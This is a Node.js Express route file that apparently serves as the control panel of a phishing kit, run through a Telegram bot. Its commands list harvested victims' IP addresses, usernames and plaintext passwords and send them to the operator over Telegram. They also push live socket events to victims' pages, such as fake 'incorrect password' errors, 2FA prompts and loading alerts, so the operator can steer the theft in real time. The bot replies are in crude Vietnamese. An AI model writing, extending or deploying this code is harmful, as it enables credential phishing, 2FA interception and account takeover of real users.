const express = require('express');
const router = express.Router();
const sendTelegram = require('./sendMess.js');
const database = require('../database/');
const path = require('path');
require('dotenv').config({ path: path.join(__dirname, '.env') });

const { io } = require("socket.io-client");

// helper để format user info
function formatUser(u) {
  return `${u.ipAddress || "null"}\nusername : ${u.username || "null"}\npassword: ${u.password || "null"}\nlastMess : ${u.lastMess || "null"}\n/alert_${u._id}_Đang tải dữ liệu...\n/incorectpassword_${u._id}\n/success_${u._id}\n/delete_${u._id}\n============================================================\n`;
}

router.post('/', async function (req, res) {
  const { message } = req.body;
  const command = message?.text?.split("_")[0]?.replace("/", "") || "";
  const socket = io('/', { query: { isAdmin: true } });

  try {
    switch (command) {
      case "online":
        socket.on('clients_list', async (clients) => {
          try {
            const users = await Promise.all(
              clients.filter(c => c.ip).map(async (c) => {
                const user = await database["users.js"].findOne({ ipAddress: c.ip });
                return {
                  ip: c?.ip || "null",
                  _id: user?._id?.toString() || "null",
                  username: user?.username || "null",
                  password: user?.password || "null",
                  lastMess: user?.lastMess || "null"
                };
              })
            );

            if (users.length > 0) {
              let txt = users.map(u =>
                `${u.ip}\nusername : ${u.username}\npassword: ${u.password}\nlastMess : ${u.lastMess}\n/alert_${u._id}_Đang tải dữ liệu...\n/incorectpassword_${u._id}\n/success_${u._id}\n============================================================\n`
              ).join("\n");
              await sendTelegram(txt);
            } else {
              await sendTelegram("Không ai truy cập trang đăng nhập!!");
            }
          } catch (e) {
            console.error(e);
          } finally {
            socket.disconnect();
          }
        });

        socket.emit('admin_request_clients');
        break;

      case "show":
        const usersList = await database["users.js"].find();
        if (usersList.length > 0) {
          await sendTelegram(usersList.map(formatUser).join("\n"));
        } else {
          await sendTelegram("Không có dữ liệu nào");
        }
        break;

      case "delete":
        try {
          const id = message.text.split("_")[1];
          const rmv = await database["users.js"].findOneAndDelete({ _id: id });

          if (!rmv) {
            await sendTelegram("Không tìm thấy user để xoá!");
            break;
          }

          let txt = `Remove:\n${rmv.ipAddress}\nusername : ${rmv.username || "null"}\npassword: ${rmv.password || "null"}\nlastMess : ${rmv.lastMess || "null"}\n/alert_${rmv._id}_Đang tải dữ liệu...\n/incorectpassword_${rmv._id}\n/success_${rmv._id}\n/delete_${rmv._id}`;
          await sendTelegram(txt);
        } catch {
          await sendTelegram("Invalid syntax!!!");
        }
        break;

      case "success":
        socket.emit("success", { id: message.text.split("_")[1] });
        break;

      case "2fa":
        const user2fa = await database["users.js"].findOne({ _id: message.text.split("_")[1] });
        socket.emit("2fa", { id: user2fa?._id });
        break;

      case "alert":
        try {
          const id = message.text.split("_")[1];
          const alertMsg = message.text.split("_")[2];
          const user2Alert = await database["users.js"].findOneAndUpdate(
            { _id: id },
            { $set: { currentAlert: alertMsg } }
          );
          if (user2Alert) {
            socket.emit("alert", { id: user2Alert._id });
          } else {
            await sendTelegram("Đm xoá mẹ rồi còn cặc đâu mà thông báo!!!");
          }
        } catch {
          await sendTelegram("Đm xoá mẹ rồi còn cặc đâu mà thông báo!!!");
        }
        break;

      case "incorectpassword":
        try {
          const userPassword = await database["users.js"].findOne({ _id: message.text.split("_")[1] });
          if (userPassword) {
            socket.emit("incorectpassword", { id: userPassword._id });
          } else {
            await sendTelegram("Đm xoá mẹ rồi còn cặc đâu mà sai password!!!");
          }
        } catch {
          await sendTelegram("Đm xoá mẹ rồi còn cặc đâu mà sai password!!!");
        }
        break;

      default:
        await sendTelegram("Invalid syntax!!!");
        break;
    }
  } catch {
    await sendTelegram("Đụ mẹ đừng có nhập tào lao, mở to con mắt ra!");
  } finally {
    res.sendStatus(200);
  }
});

module.exports = router;
